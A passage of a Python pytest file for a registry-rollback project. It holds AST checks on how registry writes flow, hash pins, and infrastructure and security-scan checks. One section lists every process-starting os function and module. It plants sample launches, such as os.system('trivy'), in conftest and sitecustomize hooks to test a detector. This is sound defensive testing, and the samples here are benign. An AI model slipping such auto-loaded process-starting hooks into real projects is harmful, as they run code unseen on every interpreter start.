    assert _replicas_get_the_pointer_only_through_the_replicated_registry(tmp_path)
    aliased = m7 + "\n\nwrite = Registry.direct_write\n"
    (tmp_path / "experiments" / "m7_regions.py").write_text(aliased)
    monkeypatch.setitem(_M7_PATH_SHA256, "experiments/m7_regions.py", hashlib.sha256(
        ast.unparse(ast.parse(aliased)).encode()).hexdigest())
    assert not _replicas_get_the_pointer_only_through_the_replicated_registry(tmp_path)


#: The files outside registry/ and fleet/network.py that an M7 run executes and
#: that call a registry, each by the SHA-256 of its whole source as
#: ast.unparse prints it.
_M7_PATH_SHA256 = {
    "experiments/m7_regions.py":
        "f018c52b5eea6e3538f9779c60f2449f33b049e95e15f2baa3b542439b0be1db",
    "experiments/m1_rollback.py":
        "e00f9ae048a9c61458a2df117f870c6661569dfb0f066d98f83c93b831c1558e",
    "experiments/common.py":
        "6ed73c846e25720dad3afce2d47352d6a59743efbca67fb1a7c379a911be8eed",
    "fleet/robot.py":
        "6a03644daf7ebc718dc429fff2ed8644319cd0cf92bf2f3246a3248a83470c3d",
}


def _m7_writes_at_run_time():
    """Each call one M7 run makes to a registry writer (promote, rollback,
    direct_write, silent_write), as (writer, whether its replicated registry
    had been built, whether the call came from inside the promote or rollback
    of that replicated registry); then each store of a registry's pointer made
    outside a writer and after the registry's first, as ("store", the same two
    flags); then ("read at the replica", whether the run read a region's
    replica). Recorded by wrapping the writers and the replicated registry and
    by holding the pointer in a property for the run, all restored after."""
    from experiments import m7_regions
    from registry import store
    seen, stores, state = [], [], {"built": False, "inside": 0, "writing": 0, "reads": 0}
    promote, rollback = store.Registry.promote, store.Registry.rollback
    direct_write, silent_write = store.Registry.direct_write, store.Registry.silent_write
    base = m7_regions.ReplicatedRegistry
    pointers = {}

    def recording(name, real):
        def wrapped(self, *a, **k):
            seen.append((name, state["built"], state["inside"] > 0))
            state["writing"] += 1
            try:
                return real(self, *a, **k)
            finally:
                state["writing"] -= 1
        return wrapped

    def read_pointer(self):
        return pointers[id(self)][1]

    def store_pointer(self, value):
        if id(self) in pointers and not state["writing"]:
            stores.append(("store", state["built"], state["inside"] > 0))
        pointers[id(self)] = (self, value)

    class Watched(base):
        def __init__(self, *a, **k):
            super().__init__(*a, **k)
            state["built"] = True

        def promote(self, *a):
            state["inside"] += 1
            try:
                return base.promote(self, *a)
            finally:
                state["inside"] -= 1

        def rollback(self, *a):
            state["inside"] += 1
            try:
                return base.rollback(self, *a)
            finally:
                state["inside"] -= 1

        def desired_for(self, robot):
            state["reads"] += 1
            return base.desired_for(self, robot)

    try:
        setattr(store.Registry, "desired", property(read_pointer, store_pointer))
        setattr(store.Registry, "promote", recording("promote", promote))
        setattr(store.Registry, "rollback", recording("rollback", rollback))
        setattr(store.Registry, "direct_write", recording("direct_write", direct_write))
        setattr(store.Registry, "silent_write", recording("silent_write", silent_write))
        setattr(m7_regions, "ReplicatedRegistry", Watched)
        m7_regions.run()
    finally:
        delattr(store.Registry, "desired")
        setattr(store.Registry, "promote", promote)
        setattr(store.Registry, "rollback", rollback)
        setattr(store.Registry, "direct_write", direct_write)
        setattr(store.Registry, "silent_write", silent_write)
        setattr(m7_regions, "ReplicatedRegistry", base)
    return seen + stores + [("read at the replica", state["reads"] > 0)]


def _replicas_get_the_pointer_only_through_the_replicated_registry(root=_ROOT):
    """A region's replica starts from the registry's pointer; a promote and
    a rollback through the replicated registry reach it; a direct write made
    once the region has acknowledged does not, and one made while a resend is
    pending reaches it by that resend; and experiments/m7_regions.py writes
    the pointer once on the registry before the replicated registry is built
    and after that only through the replicated registry's promote and
    rollback, and names neither write around it, as an attribute, a name or
    a string, nor getattr, setattr, delattr, vars, exec or eval; the four files
    outside registry/ and fleet/network.py that an M7 run executes and that
    call a registry are pinned in _M7_PATH_SHA256 and match their pins; and one M7
    run, with the writers wrapped, makes exactly those three writes, the two
    after the replicated registry is built from inside its promote and
    rollback, stores the registry's pointer nowhere else, and reads its
    robots' pointer at the replicas."""
    from fleet.network import Network
    from registry.replicated import ReplicatedRegistry
    weights, rec = common.build()[0], common.build()[1]

    def built():
        reg, _log = common.new_registry()
        for clock, version in ((1, "v1"), (2, "v2")):
            reg.register(clock, version, weights, rec)
            reg.approve(clock, version)
        return reg

    reg = built()
    reg.promote(3, "v1")
    net = Network(1, {"a": 3}, 0.0)
    rr = ReplicatedRegistry(reg, net, ["a"])
    start = rr.replicas["a"].desired
    rr.promote(5, "v2")
    for clock in range(5, 200):
        rr.step(clock)
    through = rr.replicas["a"].desired
    rr.rollback(200, "v1", "r")
    for clock in range(200, 400):
        rr.step(clock)
    back = rr.replicas["a"].desired
    reg.direct_write(400, "v2")
    for clock in range(400, 900):
        rr.step(clock)
    around = (reg.desired, rr.replicas["a"].desired)
    reg = built()
    net = Network(1, {"a": 3}, 0.0)
    rr = ReplicatedRegistry(reg, net, ["a"])
    net.partition("a", 5, 6)
    rr.promote(5, "v1")
    reg.direct_write(6, "v2")
    for clock in range(6, 900):
        rr.step(clock)
    pending = rr.replicas["a"].desired
    m7 = (root / "experiments" / "m7_regions.py").read_bytes()
    calls = [n for n in ast.walk(ast.parse(m7)) if isinstance(n, ast.Call)]
    built_at = [n.lineno for n in calls if ast.unparse(n.func) == "ReplicatedRegistry"]
    writes = sorted((n.lineno, ast.unparse(n.func)) for n in calls
                    if isinstance(n.func, ast.Attribute) and n.func.attr in
                    ("promote", "rollback", "direct_write", "silent_write", "desired"))
    stores = [n for n in ast.walk(ast.parse(m7))
              if isinstance(n, ast.Attribute) and not isinstance(n.ctx, ast.Load)
              and n.attr == "desired"]
    named = _writes_around_the_replicated_registry(m7)
    return (start == "v1" and through == "v2" and back == "v1" and around == ("v2", "v1")
            and pending == "v2" and len(built_at) == 1 and not stores and not named
            and [w for _line, w in writes] == ["reg.promote", "rr.promote", "rr.rollback"]
            and writes[0][0] < built_at[0] < writes[1][0]
            and _m7_writes_at_run_time() == [("promote", False, False), ("promote", True, True),
                                             ("rollback", True, True),
                                             ("read at the replica", True)]
            and set(_M7_PATH_SHA256) == {"experiments/m7_regions.py", "experiments/m1_rollback.py",
                                         "experiments/common.py", "fleet/robot.py"}
            and all(hashlib.sha256(ast.unparse(ast.parse((root / rel).read_bytes())).encode())
                    .hexdigest() == sha for rel, sha in _M7_PATH_SHA256.items()))


def _shell_commands(text):
    """The words of each shell command in `text`, continuation lines joined
    and comments dropped."""
    for line in re.sub(r"\\\n", " ", text).split("\n"):
        words = []
        for word in line.split():
            if word.startswith("#"):
                break
            words.append(word)
        if words:
            yield words


def _init_takes_no_backend_and_a_read_only_lock(root=_ROOT):
    """Each command naming init, quoted or not, but an echo and a CI step's
    name, in tf_check.sh and in CI, one in each, carries
    -backend=false and -lockfile=readonly once each and no other backend or
    lockfile flag, outside any comment."""
    inits = [(rel, words) for rel in ("scripts/tf_check.sh", ".github/workflows/ci.yml")
             for words in _shell_commands((root / rel).read_text())
             if "init" in [w.strip("'\"") for w in words] and words[0] != "echo"
             and words[:2] != ["-", "name:"]]
    return [rel for rel, _ in inits] == ["scripts/tf_check.sh", ".github/workflows/ci.yml"] \
        and all(words.count("-backend=false") == 1 and words.count("-lockfile=readonly") == 1
                and not [w for w in words if w.lstrip("-").startswith(("backend", "lockfile"))
                         and w not in ("-backend=false", "-lockfile=readonly")]
                for _, words in inits)


def _one_token_secret_names_the_trainer_account(root=_ROOT):
    """Across every manifest in k8s/, the items of any document that lists
    them included, there is one
    Secret: a service-account token in serviceaccounts.yaml, in namespace
    fleetrb, naming the trainer account declared beside it, and carrying no
    data of its own."""
    checker = _load_script("check_infra_claims")
    checker.ROOT = root
    manifest = checker._manifest
    docs = []
    for path in sorted((root / "k8s").iterdir()):
        for doc in manifest("k8s/" + path.name) if path.suffix in (".yaml", ".yml") else []:
            items = doc["items"] if isinstance(doc, dict) and isinstance(doc.get("items"), list) \
                else [doc]
            docs += [(path.name, d) for d in (items if isinstance(items, list) else [items])]
    secrets = [(name, d) for name, d in docs if isinstance(d, dict) and d.get("kind") == "Secret"]
    trainer = [d for name, d in docs if name == "serviceaccounts.yaml" and isinstance(d, dict)
               and d.get("kind") == "ServiceAccount" and d.get("metadata", {}).get("name") == "trainer"
               and d["metadata"].get("namespace") == "fleetrb"]
    if len(secrets) != 1 or len(trainer) != 1:
        return False
    name, secret = secrets[0]
    meta = secret.get("metadata", {})
    return (name == "serviceaccounts.yaml" and set(secret) == {"apiVersion", "kind", "metadata", "type"}
            and secret["type"] == "kubernetes.io/service-account-token"
            and meta.get("namespace") == "fleetrb"
            and meta.get("annotations") == {"kubernetes.io/service-account.name": "trainer"})


def _the_bandit_digest_is_labeled_its_version(root=_ROOT):
    """BANDIT is assigned once, to a digest labeled bandit 1.9.4, and named
    nowhere else but where it is read; the one command that runs bandit, by
    either docker spelling anywhere in it, uses it and no other image; the
    published reading names it."""
    script = (root / "scripts" / "security_scan.sh").read_text()
    assigned = re.findall(r"(?m)^[^#\n]*\bBANDIT\+?=(.*)$", script)
    pinned = re.fullmatch(r'"([^"]+@sha256:[0-9a-f]{64})"  # bandit 1\.9\.4', assigned[0]) \
        if len(assigned) == 1 else None
    commands = list(_shell_commands(script))
    runs = [w for w in commands if any(w[i:i + 2] == ["docker", "run"]
                                       or w[i:i + 3] == ["docker", "container", "run"]
                                       for i in range(len(w)))
            and any("BANDIT" in x or "bandit" in x for x in w)]
    bare = re.findall(r"(?<![$\w{])BANDIT\b(?!\+?=)", "\n".join(" ".join(w) for w in commands))
    reading = json.loads((root / "security" / "bandit_reading.json").read_text())
    return (pinned is not None and len(runs) == 1 and runs[0].count('"$BANDIT"') == 1 and bare == []
            and not [w for w in runs[0] if "@sha256:" in w or "bandit/bandit" in w]
            and reading["image"] == pinned.group(1))


def _a_fixed_launch_list(node):
    """A list of string constants and of the suite's own fixed values, or a
    sum of such lists, or the suite's list of its entries' test ids."""
    if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Add):
        return _a_fixed_launch_list(node.left) and _a_fixed_launch_list(node.right)
    if isinstance(node, ast.ListComp):
        return ast.unparse(node) == "[m['test'] for m in MUTATIONS]"
    return isinstance(node, ast.List) and bool(node.elts) and all(
        (isinstance(e, ast.Constant) and isinstance(e.value, str))
        or ast.unparse(e) in ("python_bin()", "str(ROOT)", "m['test']", "name") for e in node.elts)


def _six_subprocess_runs_in_the_mutation_suite(root=_ROOT):
    """subprocess is imported once in the tree, by the mutation suite, and no
    file outside tests/ reads another module's `subprocess`; the suite names
    subprocess only to call subprocess.run directly, six times, or to read
    subprocess.TimeoutExpired (no alias, no getattr, no string), each run with
    a fixed list whose first word is git or the suite's python, the keywords
    it needs and no other; two git runs, four of python -m pytest, where the
    suite's python, docstring aside, is the venv's interpreter or the one
    running it."""
    imports, handed = [], []
    todo = [root]
    while todo:
        for path in todo.pop().iterdir():
            rel = path.relative_to(root).as_posix()
            if path.name in (".venv", ".git", "__pycache__") or rel == "terraform/.terraform":
                continue
            if path.is_dir() and not path.is_symlink():
                todo.append(path)
            elif path.suffix == ".py":
                for node in ast.walk(ast.parse(path.read_bytes())):
                    names = [a.name for a in node.names] if isinstance(node, ast.Import) else \
                        [node.module or ""] if isinstance(node, ast.ImportFrom) else []
                    imports += [(rel, ast.unparse(node))
                                for n in names if n.split(".")[0] == "subprocess"]
                    if isinstance(node, ast.Attribute) and node.attr == "subprocess" \
                            and not rel.startswith("tests/"):
                        handed.append(rel)
    tree = ast.parse((root / "scripts" / "mutation_suite.py").read_bytes())
    parent = {id(c): n for n in ast.walk(tree) for c in ast.iter_child_nodes(n)}

    def direct(name):
        up = parent[id(name)]
        return isinstance(up, ast.Attribute) and (
            up.attr == "TimeoutExpired"
            or (up.attr == "run" and isinstance(parent[id(up)], ast.Call)
                and parent[id(up)].func is up))
    loose = [n.lineno for n in ast.walk(tree)
             if (isinstance(n, ast.Name) and n.id == "subprocess" and not direct(n))
             or (isinstance(n, ast.Constant) and n.value == "subprocess")]
    python_bin = []
    for n in tree.body:
        if isinstance(n, ast.FunctionDef) and n.name == "python_bin":
            body = n.body[1:] if n.body and isinstance(n.body[0], ast.Expr) \
                and isinstance(n.body[0].value, ast.Constant) else n.body
            python_bin.append((ast.unparse(n.args), [ast.unparse(s) for s in body],
                               n.decorator_list, n.returns))
    used = sorted({n.attr for n in ast.walk(tree) if isinstance(n, ast.Attribute)
                   and isinstance(n.value, ast.Name) and n.value.id == "subprocess"})
    runs = [n for n in ast.walk(tree) if isinstance(n, ast.Call)
            and ast.unparse(n.func) == "subprocess.run"]
    firsts = []
    for n in runs:
        if len(n.args) != 1 or not _a_fixed_launch_list(n.args[0]) or not {
                k.arg for k in n.keywords} <= {"cwd", "capture_output", "text", "timeout", "env"} \
                or None in [k.arg for k in n.keywords]:
            return False
        first = n.args[0]
        while isinstance(first, ast.BinOp):
            first = first.left
        firsts.append(" ".join(ast.unparse(e) for e in first.elts[:3]))
    return (python_bin == [("", ["venv = ROOT / '.venv' / 'bin' / 'python'",
                                 "return str(venv) if venv.exists() else sys.executable"], [], None)]
            and imports == [("scripts/mutation_suite.py", "import subprocess")]
            and handed == [] and loose == []
            and used == ["TimeoutExpired", "run"] and len(runs) == 6
            and sorted(f.split()[0] for f in firsts) == ["'git'"] * 2 + ["python_bin()"] * 4
            and firsts.count("python_bin() '-m' 'pytest'") == 4)


def _the_clean_trivy_reading_is_two_low_findings():
    """The reading holds AWS-0017 and AWS-0089, one each, both LOW, in the
    network and storage modules, whose files exist."""
    reading = json.loads((_ROOT / "security" / "trivy_reading.json").read_text())
    targets = {"AWS-0017": "terraform/modules/network/main.tf",
               "AWS-0089": "terraform/modules/storage/main.tf"}
    return (reading["by_id"] == {"AWS-0017": 1, "AWS-0089": 1} and reading["by_severity"] == {"LOW": 2}
            and reading["total"] == 2 and reading["targets"] == targets
            and all((_ROOT / t).is_file() for t in targets.values()))


#: The SHA-256 of security_scan.sh's refusal block, from the gitleaks
#: configuration-file loop through the exempt-name check. The block is shell,
#: so no test runs it; any edit to it changes this, and is re-read before the
#: value is.
_REFUSAL_BLOCK_SHA256 = "3c4b9665d1c002b5ab0e0a466b51f012c44b739058ba88534ddaa8f4fea59778"


def _the_scan_refuses_a_name_gitleaks_exempts(root=_ROOT):
    """The refusal block is the one that was read, and nothing before it can
    exit or run a scanner: before it are `set -euo pipefail`, HERE's one
    assignment and the image assignments, each a single word."""
    script = (root / "scripts" / "security_scan.sh").read_text()
    start = script.find("for f in .gitleaksignore .gitleaks.toml; do\n")
    tail = ('    echo "REFUSING TO SCAN: the exempt-name check could not run (grep exit $rc)" >&2\n'
            '    exit 1\n  fi\nfi\n')
    if start < 0 or script.count(tail) != 1:
        return False
    block = script[start:script.index(tail) + len(tail)]
    before = [w for w in _shell_commands(script[:start])]
    return (hashlib.sha256(block.encode()).hexdigest() == _REFUSAL_BLOCK_SHA256
            and before[0] == ["set", "-euo", "pipefail"]
            and len(before) > 1 and " ".join(before[1]) == 'HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"'
            and all(len(w) == 1 and re.fullmatch(r'(TRIVY|GITLEAKS|BANDIT)="[^"\s;&|$`]+"', w[0])
                    for w in before[2:]))


#: The os functions that start a process.
_PROCESS_STARTERS = frozenset({"system", "popen", "fork", "forkpty", "startfile", "execl", "execle",
                               "execlp", "execlpe", "execv", "execve", "execvp", "execvpe",
                               "spawnl", "spawnle", "spawnlp", "spawnlpe", "spawnv", "spawnve",
                               "spawnvp", "spawnvpe", "posix_spawn", "posix_spawnp"})


def _process_launches(source):
    """The process-starting modules one file imports and the os
    process-starting functions it names, in the order read."""
    found = []
    for node in ast.walk(ast.parse(source)):
        names = [a.name for a in node.names] if isinstance(node, ast.Import) else \
            [node.module or ""] if isinstance(node, ast.ImportFrom) else []
        found += [n for n in names if n.split(".")[0] in
                  ("subprocess", "pty", "multiprocessing", "pexpect", "sh", "plumbum")]
        if isinstance(node, ast.ImportFrom) and node.module == "os":
            found += [a.name for a in node.names if a.name in _PROCESS_STARTERS]
        if isinstance(node, ast.Attribute) and node.attr in _PROCESS_STARTERS:
            found.append(node.attr)
    return found


#: Each test function that reads a module's `subprocess` attribute (the
#: sweep module's), with the number of reads and the SHA-256 of the whole
#: top-level function holding them, unparsed: its stub, its cases and its
#: asserts are pinned with the launch.
_SUBPROCESS_READS_ALLOWED = {
    ("tests/test_experiments.py", "_sweep_entry"): (1, "4b43157cea3af20ea3ea107f8b41869de61c6505f9570d1a56a9ac780d7dccf6"),
    ("tests/test_experiments.py", "test_the_dirty_tree_argv_is_one_git_actually_accepts"):
        (2, "7f5f12e3771c1c39fddd4f30c517556df9969db988530b6d5ca2e44c9de09c88"),
    ("tests/test_experiments.py", "test_the_security_scan_reads_the_tree_and_lets_nothing_exempt_a_finding"):
        (9, "faa29c8ef72cb1077a6f7b7fa0096575854554e26276b5086e4d366d216a9a89"),
    ("tests/test_experiments.py",
     "test_the_sweep_refuses_a_target_that_is_not_unique_or_a_mutant_that_does_not_parse"):
        (2, "88984a289ab05e60e5169b42d61834fdafc555288ff87f760ffc0f7f2d96be86"),
    ("tests/test_experiments.py", "test_the_sweep_refuses_two_entries_that_share_a_name"):
        (1, "5397098eb0199b368357a6aa9e1de6c6a47e95b646c22f58771e8549435d3558"),
}


def _the_git_test_is_skipped_only_without_git(source=None):
    """test_the_dirty_tree_argv_is_one_git_actually_accepts carries no
    decorator and no module-level mark, and its one skip is the whole body of
    an if, with no else, that asks whether git is on PATH."""
    tree = ast.parse(source if source is not None
                     else (_ROOT / "tests" / "test_experiments.py").read_bytes())
    if any(isinstance(t, ast.Name) and t.id == "pytestmark"
           for n in tree.body if isinstance(n, (ast.Assign, ast.AnnAssign))
           for t in (n.targets if isinstance(n, ast.Assign) else [n.target])):
        return False
    found = [n for n in tree.body if isinstance(n, ast.FunctionDef)
             and n.name == "test_the_dirty_tree_argv_is_one_git_actually_accepts"]
    if len(found) != 1 or found[0].decorator_list:
        return False
    skips = [n for n in ast.walk(found[0]) if isinstance(n, ast.Call)
             and ast.unparse(n.func).split(".")[-1] in ("skip", "xfail", "importorskip", "exit")]
    guards = [n for n in found[0].body if isinstance(n, ast.If) and not n.orelse
              and re.fullmatch(r"[\w.]+\.which\('git'\) is None", ast.unparse(n.test))
              and len(n.body) == 1 and isinstance(n.body[0], ast.Expr)
              and n.body[0].value in skips]
    return len(skips) == 1 and len(guards) == 1


def _m7_gives_every_link_one_latency(source=None):
    """experiments/m7_regions.py builds one Network, and hands it a latency
    map whose value for every region is one name the comprehension does not
    bind."""
    tree = ast.parse(source if source is not None
                     else (_ROOT / "experiments" / "m7_regions.py").read_bytes())
    calls = [n for n in ast.walk(tree) if isinstance(n, ast.Call) and ast.unparse(n.func) == "Network"]
    if len(calls) != 1 or len(calls[0].args) < 2 or not isinstance(calls[0].args[1], ast.DictComp):
        return False
    comp = calls[0].args[1]
    bound = {n.id for g in comp.generators for n in ast.walk(g.target) if isinstance(n, ast.Name)}
    return isinstance(comp.value, ast.Name) and comp.value.id not in bound


_FILE_KINDS = frozenset({".py", ".json", ".tf", ".hcl", ".yaml", ".yml", ".md", ".sh", ".txt"})
_TOP_LEVEL_FILES = frozenset({"LICENSE", ".gitignore", "README.md", "CLAIMS.md", "SECURITY.md",
                              "SAMPLE_RUN.md", "GITHUB_DESCRIPTION.txt", "GITHUB_TOPICS.txt"})


def _files_of_a_kind_the_tree_does_not_hold(root=_ROOT):
    """Each entry outside .git, .venv, .pytest_cache, the selfcheck sentinel
    file, .results_rebuild-* and terraform's provider cache that is not
    source, a test, a generated result or an infrastructure definition: a
    symlink; a file in __pycache__ that is not a .pyc; a file that is not
    UTF-8 text; a .md, a .txt, a LICENSE or a .gitignore anywhere but the
    top-level names of _TOP_LEVEL_FILES; a .json outside results/ and
    security/; anything else in results/; or a suffix not in _FILE_KINDS."""
    found = []
    for path in sorted(root.rglob("*")):
        rel = path.relative_to(root).as_posix()
        parts = rel.split("/")
        if (parts[0] in (".git", ".venv", ".pytest_cache") or rel == ".selfcheck-mutating"
                or parts[0].startswith(".results_rebuild-") or rel.startswith("terraform/.terraform/")):
            continue
        if path.is_symlink():
            found.append(rel)
            continue
        if not path.is_file():
            continue
        if "__pycache__" in parts:
            if path.suffix != ".pyc":
                found.append(rel)
            continue
        try:
            path.read_bytes().decode("utf-8")
        except UnicodeDecodeError:
            found.append(rel)
            continue
        if len(parts) == 1:
            if path.name not in _TOP_LEVEL_FILES:
                found.append(rel)
        elif (path.suffix not in _FILE_KINDS or path.suffix in (".md", ".txt")
              or path.name in ("LICENSE", ".gitignore")
              or (path.suffix == ".json" and parts[0] not in ("results", "security"))
              or (parts[0] == "results" and path.suffix != ".json")):
            found.append(rel)
    return found


def _the_tree_holds_only_source_tests_results_and_infrastructure(root=_ROOT):
    """No file in the tree is of a kind _files_of_a_kind_the_tree_does_not_hold lists."""
    return _files_of_a_kind_the_tree_does_not_hold(root) == []


def _subprocess_reads(source, rel):
    """{(rel, top-level name): (reads, SHA-256 of that top-level statement,
    unparsed)} for every top-level statement of one file's source that holds
    an `<expression>.subprocess` read."""
    reads = {}
    for top in ast.parse(source).body:
        count = sum(isinstance(node, ast.Attribute) and node.attr == "subprocess"
                    for node in ast.walk(top))
        if count:
            reads[(rel, getattr(top, "name", "<module>"))] = (
                count, hashlib.sha256(ast.unparse(top).encode()).hexdigest())
    return reads


#: The files Python or pytest loads beside the tests wherever they sit: a
#: conftest is loaded for the tests below it, and the site hooks at
#: interpreter start when their folder is on the path.
_LOADED_BESIDE_TESTS = frozenset({"conftest.py", "sitecustomize.py", "usercustomize.py"})


def _test_process_launches(root):
    """What could start a process in a test run beyond the launches pinned
    in _SUBPROCESS_READS_ALLOWED, in each .py file under root/tests at any
    depth and each conftest.py, sitecustomize.py or usercustomize.py
    anywhere in the tree outside .venv and .git: an import of a
    process-starting module, a name of an os function that starts one, and
    every read of a module's `subprocess` that the table does not hold
    exactly."""
    found, reads, todo = [], {}, [root]
    while todo:
        for path in sorted(todo.pop().iterdir()):
            if path.name in ("__pycache__", ".pytest_cache", ".venv", ".git"):
                continue
            if path.is_dir() and not path.is_symlink():
                todo.append(path)
                continue
            rel = path.relative_to(root).as_posix()
            if path.suffix != ".py" or not (rel.startswith("tests/")
                                            or path.name in _LOADED_BESIDE_TESTS):
                continue
            found += ["%s: %s" % (rel, n) for n in _process_launches(path.read_bytes())]
            reads.update(_subprocess_reads(path.read_bytes(), rel))
    found += ["%s::%s reads subprocess %r" % (k[0], k[1], v) for k, v in sorted(reads.items())
              if _SUBPROCESS_READS_ALLOWED.get(k) != v]
    found += ["%s::%s no longer reads subprocess" % k for k in sorted(set(_SUBPROCESS_READS_ALLOWED) - set(reads))]
    return found


def test_the_process_start_scan_finds_each_os_function_and_module_that_starts_a_process():
    """Each os function that starts a process, named off os or imported from
    it in a test, is found, and so is each process-starting module imported;
    an ordinary os call is not."""
    for name in ("system", "popen", "fork", "forkpty", "startfile", "execl", "execle", "execlp",
                 "execlpe", "execv", "execve", "execvp", "execvpe", "spawnl", "spawnle", "spawnlp",
                 "spawnlpe", "spawnv", "spawnve", "spawnvp", "spawnvpe", "posix_spawn", "posix_spawnp"):
        assert _process_launches("import os\nos.%s('x')\n" % name) == [name], name
        assert _process_launches("from os import %s\n" % name) == [name], name
    for mod in ("subprocess", "pty", "multiprocessing", "pexpect", "sh", "plumbum"):
        assert _process_launches("import %s\n" % mod) == [mod], mod
        assert _process_launches("from %s.x import y\n" % mod) == [mod + ".x"], mod
    assert _process_launches("import os, shutil\nos.getcwd()\nfrom . import z\n") == []


def test_the_test_launch_scan_refuses_every_launch_but_the_pinned_ones(tmp_path):
    """The tree's own tests pass; each of these, added at any depth, is
    refused: an import of subprocess, an os starter imported by name, a
    launch through another module's subprocess in a new test or a nested
    function, the same in a conftest or a site hook anywhere in the tree, and
    an edit anywhere in a pinned launch's test: the launch, the docker stub,
    a case or an assert."""
    real = (_ROOT / "tests" / "test_experiments.py").read_text()
    assert _test_process_launches(_ROOT) == []
    cases = {"tests/deep/helper.py": "import subprocess\n",
             "tests/test_y.py": "from os import system\n",
             "tests/test_z.py": "def test_z(mod):\n    mod.subprocess.run(['trivy'])\n",
             "tests/sub/test_q.py": "def test_q(mod):\n    def inner():\n        mod.subprocess.run(['trivy'])\n",
             "conftest.py": "def pytest_sessionstart(session):\n    mod.subprocess.run(['trivy'])\n",
             "k8s/conftest.py": "import subprocess\n",
             "sitecustomize.py": "import os\nos.system('trivy')\n",
             "scripts/usercustomize.py": "from subprocess import run\n"}
    for rel, source in cases.items():
        root = tmp_path / rel.replace("/", "_")
        (root / "tests").mkdir(parents=True)
        (root / "tests" / "test_experiments.py").write_text(real)
        assert _test_process_launches(root) == [], rel
        (root / rel).parent.mkdir(parents=True, exist_ok=True)
        (root / rel).write_text(source)
        assert _test_process_launches(root) and all(f.startswith(rel) for f in _test_process_launches(root)), rel
    pinned = '["/bin/bash", str(clean / "scripts" / ' + '"security_scan.sh")]'
    stub = "echo docker reached >&2" + "\\nexit 99"
    loosened = 'assert "exempts these by ' + 'name" in proc.stderr, proc.stderr'
    for i, (old, new) in enumerate(((pinned, '["/usr/bin/docker", "run", "trivy"]'),
                                    (stub, 'exec /usr/bin/docker \\"$@\\"'),
                                    ('"poetry' + '.lock"', '"notes.txt"'),
                                    (loosened, "pass"))):
        edited = tmp_path / ("edited-%d" % i)
        (edited / "tests").mkdir(parents=True)
        assert real.count(old) == 1, old
        (edited / "tests" / "test_experiments.py").write_text(real.replace(old, new))
        assert _test_process_launches(edited) == [
            "tests/test_experiments.py::test_the_security_scan_reads_the_tree_and_lets_nothing_exempt_a_finding "
            "reads subprocess (9, %r)" % _subprocess_reads(
                (edited / "tests" / "test_experiments.py").read_bytes(), "tests/test_experiments.py")[
                ("tests/test_experiments.py",
                 "test_the_security_scan_reads_the_tree_and_lets_nothing_exempt_a_finding")][1]], old


def _no_scanner_report_is_kept_and_no_test_runs_trivy(root=_ROOT):
    """security/ holds the three readings with their own keys, results/ holds
    the seven experiments' results, no file outside terraform/.terraform
    (the one .terraform .gitignore leaves out) holds a scanner report's JSON
    or SARIF keys, its table's summary heading or tests line, or a finding
    line but the code that reads them, each its pinned number of times, and
    SAMPLE_RUN.md's capture of the clean scan, and no test, conftest or site
    hook (see _test_process_launches) imports a module that starts a process,
    names an os function that does, or starts one through another module's
    `subprocess` beyond the launches _SUBPROCESS_READS_ALLOWED pins whole,
    each of which runs git, or bash on a copy of scripts/security_scan.sh
    with a PATH whose docker is a stub."""
    kept = sorted(p.name for p in (root / "security").iterdir())
    keys = {"bandit": ["by_rule", "by_severity", "generated_at", "image", "loc", "tool", "total"],
            "gitleaks": ["by_rule", "generated_at", "generated_at_absent_because", "image", "passes",
                         "tool", "total"],
            "trivy": ["by_id", "by_severity", "generated_at", "image", "targets", "tool", "total"]}
    readings = {tool: sorted(json.loads((root / "security" / (tool + "_reading.json")).read_text()))
                for tool in keys}
    results = sorted(p.name for p in (root / "results").iterdir())
    needles = [('"%s"' % k).encode() for k in ("Schema" + "Version", "Misconfig" + "urations",
                                               "Rule" + "ID", "Start" + "Line")] \
        + [("Report" + " Summary").encode()] \
        + [('"%s"' % k).encode() for k in ("rule" + "Id", "$" + "schema")] \
        + [("(SUCCESS" + "ES: ").encode()]
    finding = re.compile(rb"\b[A-Z]{2,4}-\d{3,5} \((?:UNKNOWN|LOW|MEDIUM|HIGH|CRITICAL)\)")
    # The files that read a report hold some of its keys, each a pinned
    # number of times; SAMPLE_RUN.md holds the clean scan's table.
    pinned = {"scripts/capture_scan.py": ((0, 1, 2, 0, 0, 0, 0, 0), []),
              "scripts/mutation_suite.py": ((1, 0, 1, 0, 0, 0, 0, 0), []),
              "tests/test_experiments.py": ((0, 1, 3, 0, 0, 0, 0, 0), []),
              "SAMPLE_RUN.md": ((0, 0, 0, 0, 1, 0, 0, 2),
                                [b"AWS-0017" b" (LOW)", b"AWS-0089" b" (LOW)"])}
    reports, todo = [], [root]
    while todo:
        for path in todo.pop().iterdir():
            rel = path.relative_to(root).as_posix()
            if path.name in (".venv", ".git", "__pycache__", ".pytest_cache") \
                    or path.name.startswith(".results_rebuild") or rel == "terraform/.terraform":
                continue
            if path.is_dir() and not path.is_symlink():
                todo.append(path)
                continue
            data = path.read_bytes()
            held = (tuple(data.count(n) for n in needles), finding.findall(data))
            if held != pinned.get(rel, ((0,) * len(needles), [])):
                reports.append(rel)
    return (kept == ["bandit_reading.json", "gitleaks_reading.json", "trivy_reading.json"]
            and readings == keys and results == ["m%d_%s.json" % p for p in (
                (1, "rollback"), (2, "monitoring"), (3, "lineage"), (4, "reproducibility"),
                (5, "governance"), (6, "canary"), (7, "regions"))]
            and reports == [] and _test_process_launches(root) == [])


def _half_quieter_fires_on_two_thirds_of_null_deploys():
    """The one row at person drift -0.5 fired on two thirds of its null
    deploys, and its published rate is that fraction."""
    rows = json.loads((_ROOT / "results" / "m2_monitoring.json").read_text())["drift"]
    half = [r for r in rows if r["person_drift"] == -0.5]
    return (len(half) == 1 and 3 * half[0]["null_alerts"] == 2 * half[0]["null_trials"]
            and half[0]["false_alarm_rate"] == round(half[0]["null_alerts"] / half[0]["null_trials"], 4))


def _the_hash_allowlist_is_sha256_alone():
    return _ALLOWED_HASHES == {"sha256"} and _weak_hash_uses() == []


# (file, sentence as published, what in the tree it states). The sentence is
# matched with its line breaks collapsed, exactly once.
_CONTROL_SENTENCES = (
    ("README.md", "the registry call advances no clock and uses nothing the registry holds but "
     "the pointer it moves and the log it appends to (none of its tables, the weights' included)",
     _registry_records_the_clock_it_is_handed_and_returns_no_time),
    ("README.md", "Both hashes are unkeyed SHA-256 over values the editor already holds.",
     _both_record_hashes_are_unkeyed_sha256),
